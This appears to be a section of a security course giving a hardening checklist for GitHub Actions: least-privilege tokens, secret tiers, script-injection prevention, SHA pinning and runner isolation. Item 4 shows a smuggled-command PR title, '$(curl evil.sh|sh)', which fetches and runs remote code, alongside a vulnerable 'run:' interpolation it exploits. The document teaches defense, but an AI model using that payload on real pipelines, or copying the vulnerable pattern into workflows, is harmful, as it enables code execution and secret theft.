# Phase 07 (Part 7) — Subsection H: GitHub Actions Security Hardening

## 7.9 Enterprise Security Checklist (Every Control Explained)

1. **Least-Privilege `GITHUB_TOKEN`:** Set workflow-level `permissions: {}` or `permissions: contents: read`, and elevate *only* on the specific job needing `packages: write`, `id-token: write`, or `security-events: write`.
2. **Three Secret Tiers:** **Repository** (lowest scope) < **Organization** (shared allow-listed repos) < **Environment** (`prod` secrets released *only* after manual reviewer approval + branch restriction!). Prefer **OIDC** over static cloud keys!
3. **Secret Masking Pitfall:** GitHub masks exact secret strings—**it does NOT mask base64/JSON-escaped transforms** (`echo "$SECRET" | base64` prints plaintext!). Never echo secrets.
4. **Script Injection Prevention (CRITICAL!):** **NEVER** interpolate untrusted `${{ github.event.pull_request.title }}`, branch names, or commit messages directly inside `run:`:
   ```yaml
   # VULNERABLE — attacker PR title `$(curl evil.sh|sh)` executes!
   # run: echo "${{ github.event.pull_request.title }}"

   # SAFE — pass through environment variable!
   env:
     PR_TITLE: ${{ github.event.pull_request.title }}
   run: printf '%s\n' "$PR_TITLE"
   ```
5. **SHA-Pin Third-Party Actions:** Mutable tags (`@v4`, `@main`) can be hijacked (as seen in real-world supply-chain compromises!). Pin external actions to their **40-char commit SHA** with a version comment (`uses: third-party/action@<40-hex-sha> # v4.1.0`) and let **Dependabot** update SHAs weekly!
6. **CodeQL (`github/codeql-action@v4`, Node 24):** Automated semantic SAST scanning on PRs & weekly schedule.
7. **Dependabot & Dependency Review (`actions/dependency-review-action`):** Fail PRs introducing new `HIGH`/`CRITICAL` CVEs or banned copyleft licenses before merge!
8. **Artifact Attestations (`actions/attest-build-provenance@v4` / `actions/attest`):** Cryptographically prove a binary/container came from *this* repo, commit, and workflow—verifiable at runtime/admission (Phase 15!).
9. **Hardened Self-Hosted Runners:** Ephemeral VMs/Kubernetes ARC pods, private repos only, restricted egress firewall, non-root execution, runner version `>= 2.327.1`, separate runner pools for untrusted PRs vs. prod deploys!
